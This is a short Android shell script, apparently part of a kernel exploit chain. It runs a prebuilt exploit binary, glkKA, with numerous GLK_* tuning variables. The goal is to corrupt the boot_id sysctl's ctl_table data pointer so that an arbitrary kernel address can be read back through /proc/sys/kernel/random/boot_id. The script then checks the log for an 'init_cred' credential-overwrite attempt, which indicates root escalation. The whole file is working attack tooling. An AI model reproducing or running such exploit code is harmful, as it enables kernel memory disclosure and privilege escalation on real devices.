#!/system/bin/sh
# Kread test: plant GLK_L5_ORACLE=<target> as boot_id's ctl_table.data and read
# the 16 bytes back through /proc/sys/kernel/random/boot_id.
#   $1 = target alias (hex)  $2 = tag
cd /data/local/tmp || exit 1
TGT=${1:-ffffff80037848d0}
TAG=${2:-k1}
LOG=/data/local/tmp/ka_$TAG.log
echo "tag=$TAG target=$TGT before=$(cat /proc/sys/kernel/random/boot_id)"
env GLK_L5=1 GLK_L5_ORACLE=$TGT GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_DRIVE=1 GLK_ARM_CHILD=1 \
    timeout 240 ./glkKA --load-prebuilt-profile ./profile.bin > "$LOG" 2>&1
echo "rc=$? after=$(cat /proc/sys/kernel/random/boot_id)"
grep -E 'oracle:|cred=init_cred attempt' "$LOG" | tail -3
